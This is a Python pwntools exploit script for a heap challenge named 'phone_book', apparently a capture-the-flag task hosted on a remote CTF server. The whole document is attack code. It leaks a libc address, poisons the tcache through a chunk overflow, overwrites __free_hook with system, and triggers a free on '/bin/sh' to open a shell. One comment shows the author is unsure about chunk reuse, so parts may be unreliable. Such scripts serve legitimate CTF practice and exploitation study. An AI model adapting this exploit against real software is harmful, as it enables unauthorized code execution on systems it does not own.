#!/usr/bin/env python3
from pwn import *
import sys
import re

context.binary = elf = ELF('./phone_book', checksec=False)
context.log_level = 'info'

libc = ELF('./libc.so.6', checksec=False)

def start():
    if len(sys.argv) > 1 and sys.argv[1] == 'remote':
        return remote('tcp.flagyard.com', 30760)
    return process('./phone_book')

def add(p, size, phone, name):
    p.sendlineafter(b'>> ', b'1')
    p.sendlineafter(b'size: ', str(size).encode())
    p.sendline(phone)
    p.send(name)

def view(p, idx):
    p.sendlineafter(b'>> ', b'2')
    p.sendlineafter(b': ', str(idx).encode())
    return p.recvuntil(b'\n 1-', drop=True)

def delete(p, idx):
    p.sendlineafter(b'>> ', b'3')
    p.sendlineafter(b': ', str(idx).encode())

p = start()

log.info("[1] Leak libc")

add(p, 0x500, b'AAAA', b'A'*50)  # 0
add(p, 0x500, b'BBBB', b'B'*50)  # 1  
add(p, 0x20, b'CCCC', b'C'*16)   # 2

delete(p, 0)
data = view(p, 0)
match = re.search(rb'number: (\d+)', data)
leak = int(match.group(1))
libc_base = leak - 0x3ebc40 - 96
log.success(f"libc: {hex(libc_base)}")

system = libc_base + libc.symbols['system']
free_hook = libc_base + libc.symbols['__free_hook']

log.info("[2] Tcache poisoning")

# Continue adding after the deleted one
add(p, 0x68, b'DDDD', b'D'*50)  # 3 (or reuses 0?)
add(p, 0x68, b'EEEE', b'E'*50)  # 4
add(p, 0x68, b'FFFF', b'F'*50)  # 5

delete(p, 3)
delete(p, 4)

# Overflow
add(p, 0x18, b'GGGG', p64(0) + p64(0x71) + p64(free_hook))  # 6, overflows into tcache

add(p, 0x68, b'HHHH', b'/bin/sh\x00' + b'H'*50)  # 7
add(p, 0x68, b'IIII', p64(system))  # 8 - at __free_hook

delete(p, 7)

p.interactive()
